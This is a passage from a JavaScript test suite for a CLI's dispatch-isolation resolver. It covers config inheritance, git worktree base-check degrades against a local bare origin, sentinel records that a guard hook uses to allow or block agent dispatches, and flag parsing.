    for (const { root, ws } of cases) {
      const dir = createTempProject('gsd-3963-parity-');
      try {
        fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify(root));
        fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
        fs.writeFileSync(path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json'), JSON.stringify(ws));
        const env = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WORKSTREAM: 'alpha' } });
        // --default true mirrors the schema default so the key-absent shape
        // answers "true" (not opted out) instead of erroring — the same
        // effective value the resolver's degrade-to-false produces.
        const cfg = runGsdTools(['query', 'config-get', 'workflow.use_worktrees', '--raw', '--default', 'true'], dir, env);
        const iso = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env);
        assert.equal(cfg.success, true, cfg.error);
        assert.equal(iso.success, true, iso.error);
        const optedOut = cfg.output.trim() === 'false';
        assert.equal(iso.output.trim(), optedOut ? 'none' : 'harness-worktree',
          `#3963 parity: config-get says use_worktrees=${cfg.output.trim()} but dispatch-isolation says ${iso.output.trim()}`);
      } finally {
        cleanup(dir);
      }
    }
  });

  test('#3963: no root inheritance under GSD_PROJECT alone (documented contract)', (t) => {
    const dir = createTempProject('gsd-3963-proj-');
    t.after(() => cleanup(dir));
    fs.mkdirSync(path.join(dir, '.planning', 'second-product'), { recursive: true });
    // Root opted out; the scoped project config omits the key. Under
    // GSD_PROJECT alone, config-get does NOT inherit root — and neither may
    // this resolver (the ws-env gate is the boundary).
    fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify({ workflow: { use_worktrees: false } }));
    fs.writeFileSync(path.join(dir, '.planning', 'second-product', 'config.json'), JSON.stringify({ runtime: 'claude' }));

    const cfg = runGsdTools(['query', 'config-get', 'workflow.use_worktrees', '--raw', '--default', 'true'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_PROJECT: 'second-product' } }));
    const iso = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_PROJECT: 'second-product' } }));
    assert.equal(cfg.output.trim() === 'false', false,
      'fixture self-check: config-get must NOT see the root opt-out under GSD_PROJECT alone');
    assert.equal(iso.output.trim(), 'harness-worktree',
      '#3963: no root inheritance without the workstream env — parity with config-get');
  });

  test('#3963: malformed workstream config falls back to the root under the gate', (t) => {
    const dir = createTempProject('gsd-3963-malformed-');
    t.after(() => cleanup(dir));
    fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify({ workflow: { use_worktrees: false } }));
    fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
    fs.writeFileSync(path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json'), '{ not valid json');

    const iso = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WORKSTREAM: 'alpha' } }));
    assert.equal(iso.success, true, iso.error);
    assert.equal(iso.output.trim(), 'none',
      '#3963: an unreadable workstream config must degrade to the root view, matching loadConfigResolved branch B');
  });

  test('#3737: end-to-end — an opted-out project records none and the guard ALLOWS the sequential dispatch', (t) => {
    const dir = createTempProject('gsd-3737-optout-');
    t.after(() => cleanup(dir));
    writeUseWorktrees(dir, false);

    // The workflow's resolve step: a plain query (no force) records the
    // opt-out decision — the record the issue says must survive re-queries.
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'none');

    // The guard fires on the sequential inline Agent() dispatch (no
    // isolation kwarg) and must NOT deny it (#3737's user-visible symptom).
    const r = runHook(agentPayload(), dir);
    assert.equal(r.status, 0, `guard denied a sequential dispatch under the opt-out sentinel: stdout=${r.stdout} stderr=${r.stderr}`);
  });
});

describe('#4222 — the #683 base-check degrade is re-derived by the resolver, so a plain re-query cannot clobber it', () => {
  // #4222 — the #683 worktree base-check auto-degrade (HEAD diverged from the
  // fork base the harness forks worktrees from, origin/HEAD) was decided ONLY
  // in workflow shell, after the resolve, and recorded via
  // `--force-isolation none`. Unlike the #3737 opt-out, the resolver did not
  // re-derive it, so any plain re-query — the orchestrator's own `--json`
  // harnessFlag read, a subagent's gsd_run traffic — re-persisted
  // `harness-worktree` over the record and the guard then denied the
  // sequential dispatch the degrade had mandated.
  //
  // Real git, real `origin`: a bare repo stands in for the remote so
  // origin/HEAD resolves the same way the harness's fork base does. No
  // network, no mocked execGit — the resolver must reach the same evaluation
  // the `worktree base-check` subcommand runs.
  function git(args, cwd) {
    return gitOrThrow(args, { cwd });
  }

  function writeClaudeConfig(dir) {
    fs.writeFileSync(
      path.join(dir, '.planning', 'config.json'),
      JSON.stringify({ runtime: 'claude', workflow: { use_worktrees: true } }),
    );
  }

  /** A git project whose HEAD is pushed to a local bare `origin`, with origin/HEAD set. */
  function projectWithOrigin(t, prefix) {
    const dir = createTempGitProject(prefix);
    const bare = fs.mkdtempSync(path.join(os.tmpdir(), `${prefix}origin-`));
    t.after(() => {
      cleanup(dir);
      cleanup(bare);
    });
    git(['init', '--bare'], bare);
    git(['remote', 'add', 'origin', bare], dir);
    const branch = git(['rev-parse', '--abbrev-ref', 'HEAD'], dir).trim();
    git(['push', '-u', 'origin', branch], dir);
    git(['symbolic-ref', 'refs/remotes/origin/HEAD', `refs/remotes/origin/${branch}`], dir);
    writeClaudeConfig(dir);
    return { dir, branch };
  }

  /** Advance local HEAD one commit past origin/HEAD — the #683 divergence. */
  function diverge(dir) {
    fs.appendFileSync(path.join(dir, 'README.md'), 'local divergence\n');
    git(['add', '-A'], dir);
    git(['commit', '-m', 'local commit not on origin'], dir);
    assert.notEqual(
      git(['rev-parse', 'HEAD'], dir).trim(),
      git(['rev-parse', 'origin/HEAD'], dir).trim(),
      'precondition: HEAD must differ from origin/HEAD',
    );
  }

  const env = (dir) => isolatedEnv({ home: dir, claudeConfigDir: path.join(dir, '.claude'), override: { GSD_RUNTIME: 'claude' } });

  test('#4222: HEAD == origin/HEAD — a fresh run records the natural harness-worktree capability (nothing is sticky)', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');

    const result = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree');
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'a non-diverged repo must keep the natural capability');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
    assert.equal(sentinel.phase, '1');
  });

  test('#4222: HEAD diverged — a plain re-query records none and does not clobber the forced record', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);

    // The workflow's own re-record step after its shell base-check.
    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'none'],
      dir,
      env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    assert.equal(forced.output.trim(), 'none');
    assert.equal(readSentinelRaw(dir).isolation, 'none');

    // The plain re-query that pre-fix flipped the sentinel back to
    // harness-worktree (#4222 reproduction — the `--json` harnessFlag read).
    const requery = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '1'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', '#4222: a plain re-query must not re-persist the host capability over the base-check degrade');
    assert.equal(sentinel.harness_flag, null);
    assert.equal(sentinel.phase, '1');
  });

  test('#4222: HEAD diverged — stdout still reports the host capability (the shell fail-closed guard depends on it)', (t) => {
    // The degrade is applied to the RECORDED decision only. Every dispatch
    // site treats an unguarded `none` on stdout as "this runtime declares no
    // executor-isolation primitive" and exits 1, so the resolver's stdout
    // contract must not change — the shell still runs its own base-check
    // and prints the divergence message from it.
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);

    const raw = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(raw.success, true, raw.error);
    assert.equal(raw.output.trim(), 'harness-worktree', 'stdout is the capability, not the recorded decision');

    const json = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '1'], dir, env(dir));
    assert.equal(json.success, true, json.error);
    const parsed = JSON.parse(json.output);
    assert.equal(parsed.isolation, 'harness-worktree');
    assert.equal(parsed.harnessFlag, 'isolation="worktree"');

    // ...while the sentinel — the guard's input — carries the degrade from
    // the very first plain query, with no prior `--force-isolation` record.
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.harness_flag, null);
  });

  test('#4222: HEAD diverged — the degrade wins over --force-isolation harness-worktree (mirrors #3737)', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);

    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'harness-worktree'],
      dir,
      env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    assert.equal(forced.output.trim(), 'harness-worktree', 'stdout honours the force');
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'the harness would still fork from the diverged base — the record must say none');
  });

  test('#4222: not sticky — once origin/HEAD catches up to HEAD, a plain re-query records harness-worktree again', (t) => {
    const { dir, branch } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);

    const first = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(first.success, true, first.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'precondition: the diverged run recorded none');

    // Push local HEAD to origin so origin/HEAD == HEAD again.
    git(['push', 'origin', branch], dir);
    assert.equal(git(['rev-parse', 'HEAD'], dir).trim(), git(['rev-parse', 'origin/HEAD'], dir).trim());

    const second = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(second.success, true, second.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'the evaluation reads live git state — a prior none must not persist');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
  });

  test('#4222: the resolved mode is threaded into the evaluation — orchestrator-worktree honours worktree.baseRef:"head" (#3659)', (t) => {
    // In orchestrator-worktree mode GSD itself creates the worktree from the
    // orchestrator HEAD, so baseRef "head" legitimately suppresses the
    // divergence check; in harness-worktree mode it never did (#48). The
    // resolver must pass the mode it resolved, not default to harness.
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);
    fs.mkdirSync(path.join(dir, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(dir, '.claude', 'settings.local.json'),
      JSON.stringify({ worktree: { baseRef: 'head' } }),
    );

    const codex = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1'],
      dir,
      { ...env(dir), GSD_RUNTIME: 'codex' },
    );
    assert.equal(codex.success, true, codex.error);
    assert.equal(codex.output.trim(), 'orchestrator-worktree', 'precondition: codex resolves to orchestrator-worktree');
    assert.equal(readSentinelRaw(dir).isolation, 'orchestrator-worktree', 'baseRef "head" suppresses the check where GSD creates the worktree');

    // Since #4588 the Claude Code harness is measured to honour baseRef "head"
    // too, so with no WorktreeCreate hook the same repo keeps the capability
    // under harness-worktree (the #48 "harness ignores it" premise is retired).
    const claude = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(claude.success, true, claude.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree', 'the harness honours baseRef "head" where no WorktreeCreate hook replaces it (#4588)');
  });

  test('#4630: a WorktreeCreate hook host re-derives the #4881 interlock — the resolver records none and the CLI base-check agrees', (t) => {
    // #4881: a WorktreeCreate hook replaces the harness's worktree creation, so
    // baseRef "head" says nothing about the fork base there and the base-check
    // compares against origin/HEAD. That interlock is derived from settings the
    // resolver reads on every call, so it belongs to the shared derivation
    // (evaluateWorktreeBaseDegradeForCwd), not the CLI wrapper: had it stayed in
    // cmdWorktreeBaseCheck, this repo would degrade on the CLI and record
    // harness-worktree from the resolver — the disagreement #4222's extraction
    // exists to rule out.
    const { dir } = projectWithOrigin(t, 'gsd-4630-hookhost-');
    diverge(dir);
    fs.mkdirSync(path.join(dir, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(dir, '.claude', 'settings.local.json'),
      JSON.stringify({
        worktree: { baseRef: 'head' },
        hooks: { WorktreeCreate: [{ hooks: [{ type: 'command', command: 'true' }] }] },
      }),
    );

    const cli = runGsdTools(['query', 'worktree.base-check', '--mode', 'harness-worktree', '--pick', 'reason'], dir, env(dir));
    assert.equal(cli.success, true, cli.error);
    assert.equal(cli.output.trim(), 'baseref-head-bypassed-by-hook', 'precondition: the CLI base-check degrades on the hook host');

    const resolved = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(resolved.success, true, resolved.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', 'the resolver must reach the same verdict the CLI base-check emits');
    assert.equal(sentinel.decided_by, 'resolver', 'a settings-derived degrade is re-derivable, so a later plain query re-evaluates it');
  });

  test('#4222: end-to-end — after a plain re-query on a diverged repo the guard ALLOWS the sequential dispatch', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-basecheck-');
    diverge(dir);

    // The workflow's resolve → shell base-check → `--force-isolation none`
    // re-record, then the plain `--json` read that clobbered the record
    // pre-fix (the originating session's first denial).
    const forced = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'none'],
      dir,
      env(dir),
    );
    assert.equal(forced.success, true, forced.error);
    const requery = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '1'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);

    // The guard fires on the sequential inline Agent() dispatch (no
    // isolation kwarg) and must NOT deny it (#4222's user-visible symptom).
    const r = runHook(agentPayload(), dir, isolatedEnv({ home: dir, claudeConfigDir: path.join(dir, '.claude'), override: { GSD_HOME: dir } }));
    assert.equal(r.status, 0, `guard denied a sequential dispatch after a plain re-query on a diverged repo: stdout=${r.stdout} stderr=${r.stderr}`);
  });

  test('#4222: a PLAN-SCOPED plain re-record does not re-derive the base check — HEAD moving mid-run keeps the plan on harness-worktree', (t) => {
    // The run's base check is taken at the phase-level resolve (and between
    // waves, #1369). HEAD can still move after a plan was decided `true`: in a
    // mixed wave a sequential plan commits on the main tree first. A plain query
    // scoped to the plan, which is what the per-plan gate runs when it cannot read
    // the capability, must still record it, or the guard allows that plan's
    // flag-less spawn.
    const { dir } = projectWithOrigin(t, 'gsd-4222-planscope-');
    const hookEnv = isolatedEnv({ home: dir, claudeConfigDir: path.join(dir, '.claude'), override: { GSD_HOME: dir } });
    const dispatch = (plan) => agentPayload({
      tool_input: { subagent_type: 'gsd-executor', prompt: `[gsd:dispatch phase="1" plan="${plan}"] Execute the plan.` },
    });

    const phase = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(phase.success, true, phase.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree', 'precondition: the phase-level resolve did not degrade');

    diverge(dir);
    const phaseAgain = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1'], dir, env(dir));
    assert.equal(phaseAgain.success, true, phaseAgain.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'control: a query naming no plan still re-derives the degrade on the moved HEAD');

    const plan = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1', '--plan', '01-02'], dir, env(dir));
    assert.equal(plan.success, true, plan.error);
    assert.equal(plan.output.trim(), 'harness-worktree');
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'the plan-scoped record keeps the per-plan decision');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
    assert.equal(sentinel.plan, '01-02');
    assert.equal(sentinel.decided_by, 'resolver');

    const flagless = runHook(dispatch('01-02'), dir, hookEnv);
    assert.equal(flagless.status, 2, `the guard must refuse the flag-less spawn of a plan decided harness-worktree: stdout=${flagless.stdout} stderr=${flagless.stderr}`);
    assert.equal(JSON.parse(flagless.stdout).decision, 'block');
  });

  test('#4222: a FORCED plan-scoped record does not re-derive the base check either — the per-plan gate\'s `true` branch on a moved HEAD', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-planscope-');
    diverge(dir);

    const unscoped = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1', '--force-isolation', 'harness-worktree'], dir, env(dir));
    assert.equal(unscoped.success, true, unscoped.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'control: with no --plan the degrade wins over a force');

    const forced = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1', '--plan', '01-02', '--force-isolation', 'harness-worktree'], dir, env(dir));
    assert.equal(forced.success, true, forced.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'the plan keeps the capability its gate forced');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
    assert.equal(sentinel.plan, '01-02');

    const flagless = runHook(agentPayload({
      tool_input: { subagent_type: 'gsd-executor', prompt: '[gsd:dispatch phase="1" plan="01-02"] Execute the plan.' },
    }), dir, isolatedEnv({ home: dir, claudeConfigDir: path.join(dir, '.claude'), override: { GSD_HOME: dir } }));
    assert.equal(flagless.status, 2, `the guard must refuse the flag-less spawn of a plan decided harness-worktree: stdout=${flagless.stdout} stderr=${flagless.stderr}`);
  });

  test('#4222: an EMPTY --plan value (the per-plan gate\'s `"$plan_id"` after a lost shell) is still a plan-scoped write — no `none` for the whole phase', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-planscope-');
    diverge(dir);

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1', '--plan', ''], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'the flag, not its value, makes the write plan-scoped');
    assert.equal(sentinel.plan, null, 'the empty value still names no plan in the record');

    const flagless = runHook(agentPayload({
      tool_input: { subagent_type: 'gsd-executor', prompt: '[gsd:dispatch phase="1" plan="01-03"] Execute the plan.' },
    }), dir, isolatedEnv({ home: dir, claudeConfigDir: path.join(dir, '.claude'), override: { GSD_HOME: dir } }));
    assert.equal(flagless.status, 2, `a phase-scoped none would let every plan of the phase spawn flag-less: stdout=${flagless.stdout} stderr=${flagless.stderr}`);
  });

  // The flag-declaration seam reads a bare value flag as absent unless the verb's spec lists it in
  // bareEmptyFlags, so this row pins that `plan` stays a presence test for the base check.
  test('#4222: a BARE trailing --plan (no value token at all) is still a plan-scoped write', (t) => {
    const { dir } = projectWithOrigin(t, 'gsd-4222-planbare-');
    diverge(dir);

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '1', '--plan'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree', 'a bare --plan is present, so the base check is not re-derived');
    assert.equal(sentinel.plan, null, 'a bare --plan names no plan in the record');
  });
});

describe('#3045 MAJOR — --harness-flag can now accept a bare CLI-flag value (Cursor real registry value + generalized parsing)', () => {
  test('record-dispatch-isolation --harness-flag=--worktree persists the REAL cursor registry value verbatim', (t) => {
    const cursorFlag = runtimes.cursor.runtime.harnessIsolationFlag;
    assert.equal(cursorFlag, '--worktree', 'precondition: registry shape assumed by this test');

    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'harness-worktree', `--harness-flag=${cursorFlag}`, '--phase', '1'],
      dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.harness_flag, cursorFlag);
  });

  test('record-dispatch-isolation --harness-flag=<bare-flag> persists ANY bare-CLI-flag-shaped value verbatim (parser is not Cursor-specific)', (t) => {
    // A prior draft of this test asserted `runtimes.windsurf.runtime.harnessIsolationFlag
    // === '--worktree'`, assuming Windsurf's registry entry mirrors Cursor's.
    // It does not: Windsurf's `hostIntegration.dispatch.isolation` is 'none'
    // and it declares NO `harnessIsolationFlag` at all — per ADR-1239
    // (docs/adr/1239-gsd-embeddable-orchestration-engine.md:247,250),
    // `pi`/`zcode`/`windsurf` "genuinely cannot benefit and correctly stay
    // none" because they lack named/concurrent subagent dispatch, so there is
    // no per-dispatch isolation flag for Windsurf to record. That was a wrong
    // test expectation (a fabricated registry precondition), not a production
    // defect — corrected here to prove the `--harness-flag=<value>` parser
    // generalizes to any bare-CLI-flag-shaped value, not merely Cursor's
    // specific '--worktree' string (which the sub-test above already pins).
    assert.equal(
      runtimes.windsurf.runtime.harnessIsolationFlag,
      undefined,
      'precondition: windsurf declares no harnessIsolationFlag (isolation: "none", ADR-1239)',
    );

    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'harness-worktree', '--harness-flag=--isolated', '--phase', '1'],
      dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(readSentinelRaw(dir).harness_flag, '--isolated');
  });

  test('the legacy space-separated form still rejects a value that looks like another flag (unchanged, regression pin)', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'harness-worktree', '--harness-flag', '--worktree', '--phase', '1'],
      dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(readSentinelRaw(dir).harness_flag, null, 'space form must not swallow a value shaped like a flag');
  });

  test('record-dispatch-isolation still errors with usage text when --isolation is missing', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(['query', 'record-dispatch-isolation'], dir, isolatedEnv({ home: dir }));
    assert.equal(result.success, false);
    assert.match(result.error, /Usage: record-dispatch-isolation/);
  });

  test('record-dispatch-isolation accepts --plan and records it', (t) => {
    const dir = createTempProject('gsd-3045-resolver-');
    t.after(() => cleanup(dir));
    const result = runGsdTools(
      ['query', 'record-dispatch-isolation', '--isolation', 'none', '--phase', '5', '--plan', 'plan-x'],
      dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(result.success, true, result.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.phase, '5');
    assert.equal(sentinel.plan, 'plan-x');
  });
});

describe('#3045 MINOR — writer/reader sentinel path derivation now agrees for a linked worktree without its own .planning/', () => {
  function git(args, cwd) {
    gitOrThrow(args, { cwd });
  }

  test('a sentinel written from a linked worktree (via --cwd) is found by readSentinel() called with that SAME worktree path', (t) => {
    const mainRepo = fs.mkdtempSync(path.join(os.tmpdir(), 'gsd-3045-minor-main-'));
    const wtParent = fs.mkdtempSync(path.join(os.tmpdir(), 'gsd-3045-minor-wtparent-'));
    t.after(() => {
      cleanup(mainRepo);
      cleanup(wtParent);
    });
    git(['init'], mainRepo);
    git(['config', 'user.email', 'test@test.com'], mainRepo);
    git(['config', 'user.name', 'Test'], mainRepo);
    git(['config', 'commit.gpgsign', 'false'], mainRepo);
    fs.writeFileSync(path.join(mainRepo, 'README.md'), 'placeholder\n');
    git(['add', '-A'], mainRepo);
    git(['commit', '-m', 'initial commit'], mainRepo);
    // #4222: the resolver now re-derives the #683 base-check for the decision
    // it records, and a repo with no fork base at all (`fork-ref-unknown`)
    // legitimately degrades to `none` — the verdict the workflow shell already
    // reached on this shape. This test is about path derivation, not the
    // degrade, so give the fixture an origin whose HEAD matches its own and
    // the natural capability is what gets recorded.
    git(['remote', 'add', 'origin', mainRepo], mainRepo);
    git(['fetch', '--quiet', 'origin'], mainRepo);
    const mainBranch = gitOrThrow(['rev-parse', '--abbrev-ref', 'HEAD'], { cwd: mainRepo }).trim();
    git(['symbolic-ref', 'refs/remotes/origin/HEAD', `refs/remotes/origin/${mainBranch}`], mainRepo);

    // .planning/ is created AFTER the commit — uncommitted/untracked, the
    // documented shape where a linked worktree does NOT get its own copy
    // (git worktree only checks out tracked files).
    fs.mkdirSync(path.join(mainRepo, '.planning'));
    fs.writeFileSync(path.join(mainRepo, '.planning', 'config.json'), JSON.stringify({}));

    const linked = path.join(wtParent, 'linked');
    git(['worktree', 'add', linked, '-b', 'gsd-3045-minor-branch'], mainRepo);
    assert.equal(fs.existsSync(path.join(linked, '.planning')), false, 'precondition: linked worktree has no own .planning/');

    // Write FROM the linked worktree path — mirrors an orchestrator
    // running in a linked worktree calling `dispatch-isolation`.
    const result = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--cwd', linked, '--phase', '1'],
      mainRepo,
      isolatedEnv({ home: mainRepo, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);

    // The writer resolved up to the MAIN worktree (findProjectRoot(resolveMainWorktreeCwd(...))) —
    // the sentinel must NOT exist at the linked worktree's own (nonexistent) .gsd/.
    assert.equal(fs.existsSync(sentinelFile(linked)), false, 'writer must not have written under the linked worktree itself');
    assert.equal(fs.existsSync(sentinelFile(mainRepo)), true, 'writer must have resolved up to the main worktree');

    // The READER, given the raw linked-worktree cwd (exactly what a guard
    // hook receives as data.cwd / workspace_roots[i]), must derive the SAME
    // root the writer did and find the sentinel — this is the MINOR fix.
    const read = readSentinel(linked);
    assert.equal(read.present, true, 'reader must resolve the linked worktree up to the main worktree, same as the writer');
    assert.equal(read.stale, false);
    assert.equal(read.isolation, 'harness-worktree');
  });
});

describe('#2486 regression: inspect-dispatch-isolation is the sentinel-free read', () => {
  // /gsd:health (W025) and /gsd:settings (Worktrees branching) must be able to
  // learn the negotiated isolation WITHOUT recording it: the #3045 recording
  // verb stamps a phase:null/plan:null sentinel the guard hooks then enforce
  // against real executor dispatches — letting a read-only diagnostic
  // hard-block execution for the sentinel's lifetime, across sessions.

  test('inspect-dispatch-isolation resolves the declared capability and writes NO sentinel', (t) => {
    const dir = createTempProject('gsd-2486-inspect-');
    t.after(() => cleanup(dir));
    assert.equal(fs.existsSync(sentinelFile(dir)), false, 'precondition: no sentinel yet');
    const result = runGsdTools(
      ['query', 'inspect-dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(result.success, true, result.error);
    assert.equal(result.output.trim(), 'harness-worktree');
    assert.equal(
      fs.existsSync(sentinelFile(dir)),
      false,
      'inspection must not create .gsd/dispatch-isolation-sentinel.json',
    );
    assert.equal(fs.existsSync(path.join(dir, '.gsd')), false, 'inspection must not even create the .gsd dir');
  });


  test('parity: inspect resolves byte-identically to the recording verb for every registry runtime', (t) => {
    // Same negotiation implementation by construction (shared helper) — this
    // pins the contract so a future edit cannot fork the two verbs apart.
    for (const runtimeId of Object.keys(runtimes)) {
      const dir = createTempProject('gsd-2486-parity-');
      t.after(() => cleanup(dir));
      const inspected = runGsdTools(
        ['query', 'inspect-dispatch-isolation', '--raw'],
        dir,
        isolatedEnv({ home: dir, override: { GSD_RUNTIME: runtimeId } }),
      );
      assert.equal(inspected.success, true, inspected.error);
      assert.equal(
        fs.existsSync(sentinelFile(dir)),
        false,
        `${runtimeId}: inspect must not write the sentinel`,
      );

      const dispatched = runGsdTools(
        ['query', 'dispatch-isolation', '--raw'],
        dir,
        isolatedEnv({ home: dir, override: { GSD_RUNTIME: runtimeId } }),
      );
      assert.equal(dispatched.success, true, dispatched.error);
      assert.equal(
        inspected.output.trim(),
        dispatched.output.trim(),
        `${runtimeId}: the two verbs must resolve the same isolation`,
      );
    }
  });

  // #2486 review, Major 4: silently IGNORING these was the defect. The
  // recording verb applies --force-isolation after the shared helper returns,
  // so accepting-and-ignoring it here means the same argv yields 'none' from
  // dispatch and the declared capability from inspect — a caller gets a
  // different answer with no signal. Rejecting turns that into a loud usage
  // error. This test fails if the verb ever goes back to accepting them.
  for (const [flag, value] of [['--force-isolation', 'none'], ['--phase', '9'], ['--plan', 'p1']]) {
    test(`inspect REJECTS the recording-only argument ${flag}`, (t) => {
      const dir = createTempProject('gsd-2486-inspect-args-');
      t.after(() => cleanup(dir));
      // --json-errors so the assertion is on the TYPED reason, not on human
      // prose: swapping ERROR_REASON.USAGE for UNKNOWN would keep a message
      // regex green while breaking every machine consumer (#2486 review,
      // round-9 Minor 4).
      const result = runGsdTools(
        ['query', 'inspect-dispatch-isolation', '--raw', flag, value, '--json-errors'],
        dir,
        isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
      );
      assert.equal(result.success, false, `${flag} must be a usage error, not a silently ignored argument`);
      const envelope = JSON.parse(result.error.trim().split('\n').filter(Boolean).pop());
      assert.equal(
        envelope.reason,
        'usage',
        `${flag}: must be typed as a usage error — got ${JSON.stringify(envelope.reason)}`,
      );
      assert.match(
        envelope.message || '',
        /recording-only/,
        `${flag}: the message must say why the argument has no read-path meaning`,
      );
      assert.equal(fs.existsSync(sentinelFile(dir)), false, 'a rejected inspection still records nothing');
    });
  }

  test('the divergence that rejection prevents: dispatch DOES honour --force-isolation', (t) => {
    // Pins the asymmetry that makes rejection necessary rather than pedantic.
    // If a future edit moved the override into the shared helper, inspect could
    // safely accept the flag — and this test would still pass, correctly, while
